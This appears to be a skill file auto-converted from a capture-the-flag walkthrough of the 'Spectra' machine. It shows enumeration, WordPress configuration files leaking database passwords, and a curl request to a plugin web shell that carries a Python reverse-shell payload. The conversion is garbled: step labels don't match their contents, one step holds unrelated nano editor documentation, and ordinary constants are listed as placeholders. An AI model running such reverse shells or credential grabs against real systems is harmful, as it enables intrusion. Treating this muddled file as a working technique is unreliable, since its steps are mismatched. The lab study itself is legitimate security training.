---
id: challenge-walkthrough-4b2cdd
name: Walkthrough (1ff6ac)
description: 1, enumerate the ports and services 22/tcp ssh 80/tcp http nginx 1.17.4 3306/tcp mysql MySQL (unauthorized) 2, check the pages and services port 80 (http), it is powered by WordPress 5.4.2 and this service is separated into 2 part \test and \main.separate We can find http://spectra.htb/main/wp-login.php from \main but we don't have any credients. Let's check \testing, then it would redirect to \testing\index.php But if we just check \testing, we would get the File Directory Then we can just check some interesting files. \wp-config.php and \wp-config.php.save would be useful. Then we get the da
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [curl, netcat, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-becbb7a9ba2c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-becbb7a9ba2c.json` (`TECH-F53A6628ECF164DF`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
mysql -h {target_ip}

ERROR 2002 (HY000): Received error packet before completion of TLS handshake. The authenticity of the following error cannot be verified: 1130 - Host '{target_ip}' is not allowed to connect to this MySQL server
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** In some cases nano will try to dump the buffer into an emergency file. This will happen mainly if nano receives a SIGHUP or SIGTERM or runs out of memory. It will write the buffer into a file named nano.save if the buffer didn’t have a name already, or will add a “.save” suffix to the current filename. If an emergency file with that name already exists in the current directory, it will add “.save” plus a number (e.g. “.save.1”) to the current filename in order to make it unique. In multibuffer m

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
// ** MySQL settings - You can get this info from your web host ** //
/** The name of the database for WordPress */
define( 'DB_NAME', 'dev' );
/** MySQL database username */
define( 'DB_USER', 'devtest' );
/** MySQL database password */
define( 'DB_PASSWORD', 'devteam01' );
/** MySQL hostname */
define( 'DB_HOST', 'localhost' );
/** Database Charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8' );
/** The Database Collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: # Plugins WordPress 5.4.2: **Akismet Anti-Spam** Version 4.1.5 **Hello Dolly** Version 1.7.2

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl http://spectra.htb/main/wp-content/plugins/wither/wither.php --data-urlencode "0xdf=python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{target_ip}\",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
define( 'DB_NAME', 'dev' );

/** MySQL database username */
define( 'DB_USER', 'dev' );

/** MySQL database password */
define( 'DB_PASSWORD', 'development01' );

/** MySQL hostname */
define( 'DB_HOST', 'localhost' );

/** Database Charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8' );

/** The Database Collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );
```

## Placeholders to review

`ERROR`, `HY000`, `TLS`, `DB_NAME`, `DB_USER`, `DB_PASSWORD`, `DB_HOST`, `DB_CHARSET`, `DB_COLLATE`, `AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
